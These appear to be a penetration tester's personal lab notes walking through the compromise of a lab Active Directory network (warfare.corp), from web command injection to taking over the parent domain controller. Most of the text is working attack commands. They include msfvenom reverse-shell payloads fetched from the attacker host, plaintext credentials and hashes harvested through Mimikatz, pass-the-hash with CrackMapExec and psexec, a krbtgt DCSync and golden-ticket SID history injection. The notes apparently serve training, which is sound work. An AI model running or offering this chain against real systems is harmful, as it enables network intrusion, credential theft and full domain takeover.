### Initial Access
- internal ip range: 192.168.80.0/24
- external ip range: 192.168.98.0/24
- find active hosts on the system
```sh
nmap -sn <internal-ip>
nmap -sn <external-ip>
```
- external ip: 192.168.80.1, 192.168.80.10
- internal ip: not accessible via external nmap scan

- perform service version script scan over 192.168.80.10
```sh
nmap -sC -sV 192.168.80.10
```
- leads to server with 22,80,3306 ports open
- command injection on web server via email param req
- /etc/passwd reveals username `privilege` and password `Admin@962`
- login using creds via ssh

### Enumeration
- set up one ssh connection for manual and one more for automated
- set up a c2 server hosting tools and host via python http server
#### manual enumerations

```sh
sudo -l
sudo su
sudo vi -> !/bin/bash in command mode
ls -lah
cat .bash_history
cat .mysql_history
cat .vnc_log
ip a -> get other hosts connected to the machine 
nmap (if installed): nmap -sn <internal-ip-range/cidr> 
nmap -sC -sV <internal-host-ip> 
```

```sh
cd .mozilla/firefox
cd *****.default-release
ls places.sqlite
sqlite3 places.sqlite
```
- sqlite3 enum
```sql
.tables
select * from moz_bookmarks;
```
#### Results
- ip a revealed one of the hosts present in the internal ip range
- scanning -sn reveals 3 hosts: 192.168.98.2, 192.168.98.15, 192.168.98.30
- scanning 192.168.98.30 reveals it is windows machine
- scanning 192.168.98.2 reveals it is (assumption) a domain controller since `SERVICE` shows `DOMAIN` on tcp port 53
- cat .vnc_log reveals the user: child\employee and pass: Doctor@963. so user `employee` is a `domain child`
- `select * from moz_bookmarks` reveals username and password as `http://192.168.98.30/admin/index.php?user=child\john&pass=User1@#$%6` so username of domain child `john` has password `User1@#$%6`

#### automated enumerations

```sh
linpeas
```

#### Results
-  `Extracting` reveals bunch of mozilla firefox storage extractions such as cookies, databases etc
- firefox enum (go to places.sqlite as found from the linpeas output in automated enum)
- places.sqlite contains a bunch of info like firefox bookmarks etc

### Pivoting and Reverse pivoting
- we cannot access the windows machine `192.168.98.30` directly 
- host -> privilege -> windows host : host -> SOCKS PROXY -> windows host
```sh
ssh -D <socks-port> privilege@192.168.80.10 -> This will connect us to privilege server
netstat -ano | grep 9050 -> this confirms that our machine is listening on port 9050
proxychains nc 192.168.98.30 
proxychains nmap -sT 192.168.98.30
proxychains nmap -sn 192.168.98.30
```
- for rpivot we need to ensure both machines (attackbox and the compromised ssh server in this case) have the same python version installed
- in rpivot we will be the server and the target will be the client
- wget rpivot.zip and get rpivot-master
- on the attackbox `python2 server.py --server-port 9980 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 9050`
- on the ssh server `python client.py --server-ip 10.10.200.2 --server-port 9980`
- proceed with the proxychains enum on the windows target `192.168.98.30`
- make sure socks4 is there for rpivot and socks5 should be used for ssh

### Internal Access
```sh
ssh -D 9050 privilege@192.168.80.10
netstat -ano | grep 9050
#switch to a virtual environment in python
#install impacket to run psexec.py
#install crackmapexec
apt-get install -y libssl-dev libffi-dev python-dev build-essential
git clone --recursive https://github.com/byt3bl33d3r/CrackMapExec
cd CrackMapExec
poetry install
poetry run cme
#try employee and password Doctor@963
proxychains poetry run cme smb 192.168.98.30 -u employee -p Doctor@963
proxychains poetry run cme smb 192.168.98.2 -u employee -p Doctor@963
#the tutorial skipped checking for 98.15 probably because we didn't get its status in -sC -sV scan?
#now try john and User1@#$%6
#192.168.98.30 is pwned with domain child.warfare.corp
#192.168.98.2 login failure
#in other terminal where we created the python env to run psexc.py we run psexec.py
proxychains psexec.py 'child/john:User1@#$%6@192.168.98.30'
#that gives us the access to the windows machine
whoami
net user /dom
#user accounts of \\cdc.child.warfare.corp
#john and krbtgt is present in the guest row while admin row has corphead and corpmngr
ping cdc.child.warfare.corp
#this reveals 192.168.98.120 which is new ip
#we can also ping this ip from privilege machine and it works, but nmap scan didn't show this
net group /dom #this reveals all the groups in the domain
ping child.warfare.corp
ping warefare.corp #this gives 192.168.98.2
#we will now use msfbinary payload revshell because psexec is very slow
#not a good opsec approach do this only if u have proper evasion tactics but for lab sakes we do it
powershell #now go your own machine 
sudo snap install metasploit-framework
msfvenom --platform windows -p windows/shell_reverse_tcp LHOST=10.10.200.2 LPORT 9990 -f exe -o rev.exe
#now come back to powershell
iwr http://10.10.200.2:8000/rev.exe -OutFile C:\Users\john\Downloads\rev.exe
#go to downloads and execute rev.exe that gives us a reverse shell from our own machine
net user /dom
net user john /dom #this reveals that it is a domain user
net user corphead /dom #this reveals that it is a domain admin
net user corpmngr /dom #this reveals that maybe it is domain admin in some other machine to test this use
net localgroup Administrators #this doesn't show corpmngr user here
#john is under Administrator so john is a local admin which is why we were able to execute psexec
#john was able to write into smb share and thats why only we could be able to move into target machine
#psexec leverages SMB to execute the commands
#local group memberships : *Administrators
#global group memberships: *Domain Users
# this means that corpmngr is administrator somewhere
# net localgroup Administrators doesn't show corpmngr that means it is not a local admin here but its local group memberships has *Administrators so it is admin somewhere else
# we cannot use psexec on corpmngr

```

### Lateral Movement
```sh
whoami /priv
cd C:\Users #this shows that corpmngr, corphead apart from john have logged in once into the system
powershell > iwr http://10.10.200.2:8000/mimikatz.exe -OutFile C:\Users\john\downloads\mimi.exe
cd Downoads
mimi.exe
sekurlsa::logonpasswords
#copy the ntlm hash of corpmngr user
#run cme from our own machine (not the john user)
proxychains poetry run cme smb 192.168.98.2 -u corpmngr -H :<ntlm-hash>
#192.168.98.30 is john (run ipconfig)
proxychains poetry run cme smb 192.168.98.120 -u corpmngr -H :<ntlm-hash> #pwned!
proxychains psexec.py 'child/corpmngr@192.168.98.120' -hashes :<ntlm-hash> #logon to corpmngr
```

### Moving child DC to parent DC
```sh
msfvenom to get revshell
cd into corphead and iwr the revshell via powershell
#now we have a stabilised reshell
#Download PowerView.ps1 as pv.ps1
import-module .\pv.ps1
Get-ADTrust -Filter * #check if AD modules are installed ->then we don't need powerview anyways our goal is to find the relation between child and parent domain (if exists)
#direction is bidirectional , name is warfare.corp (parent domain) source is  child warfare corp and it is trustedDomain
Get-DomainTrust -Filter * #sourcename is child.warfare.corp, targetName is warfare.corp, child->parent, parent->child bidirectional
Get-ADForest
(Get-ADForest).Domains
#trust direction is both ways
net localgroup Administrators #reveals that corpmngr is local admin, so we can get the ticket so we just dump domain user creds along with kerbtgt hash
#child -> parent
#1. admin priv on child corpmngr (localadmin or domain admin)
#only the user which is local admin in that child machine can dump the kerbtgt hash
#any other admin user on other machine cannot do that
#corpmngr is already the local admin
#in the same venv as psexc.py we have secretsdump.py run it on 'child/corpmngr@192.168.98.120 with the ntlm hash just like before, it can take some time till then exec mimi.exe on corphead
#once we get kerbtgt hash we require SID of both child and parent machine
## if you don't get kerbtgt directly try this way
mimi.exe (in cmd not powershell)
lsadump::dcsync /domain:child.warfare.corp /user:krbtgt
# get the kerbtgt nthash and the kerbtgt aes256
# kerbtgt aes256-cts-hmac-sha1-96

#now get the SID of both child and parent (unique identifier)
# dump SID of child and parent
# then dump SID history injection
import-module .\pv.ps1 
#using ad modules itself gives
Get-ADDomain -Server child.warfare.corp #this gives child SID
#ParentDomain warfare.corp
#copy the DomainSID
#using powerview
Get-DomainSID -Domain warfare.corp #this gives parent SID

#for more info
Get-NetForestDomain #this gives cdc.child.warfare.corp CHILD and dc01.warfare.corp PARENT 
(Get-NetForestDomain).DomainControllers

#inject the SID of the parent into the child using mimikatz
#golden ticket SID history injection
#write this in your kate/notepad
kerberos::golden /user:Administrator /domain:child.warfare.corp /sid:<sid of child> /sids:<sid of parent>-519 /
aes256:<aeshash> /startoffset:-5 /endin:600 /renew: 10080 /ptt

#add rid value of 519 to sid of parent

#exit mimikatz 
klist
dir \\dc01.warfare.corp\C$ #trying to access directory of domain controller
#access denied so we proceed to mimikatz and paste the kate/notepad content
# Golden ticket for 'Administrator @ child.warfare.corp' successfully submitted to the current session
#note that Administrator is a new user having backward compatibility with the child
dir \\dc01.warfare.corp\C$ # access is successful
klist #now the klist changes with Administrator @ child.warfare.corp
ps.exe -accepteula \\dc01.warfare.cop cmd.exe #this might not work
#we will create a new msfvenom ninary called drev and execute it
copy drev.exe \\dc01.warfare.corp\C$\drev.exe
ps.exe -d \\dc01.warfare.corp cmd /c "C:\drev.exe"
#this makes us access inside the domain controller
#think about the AV issues throughout the process
```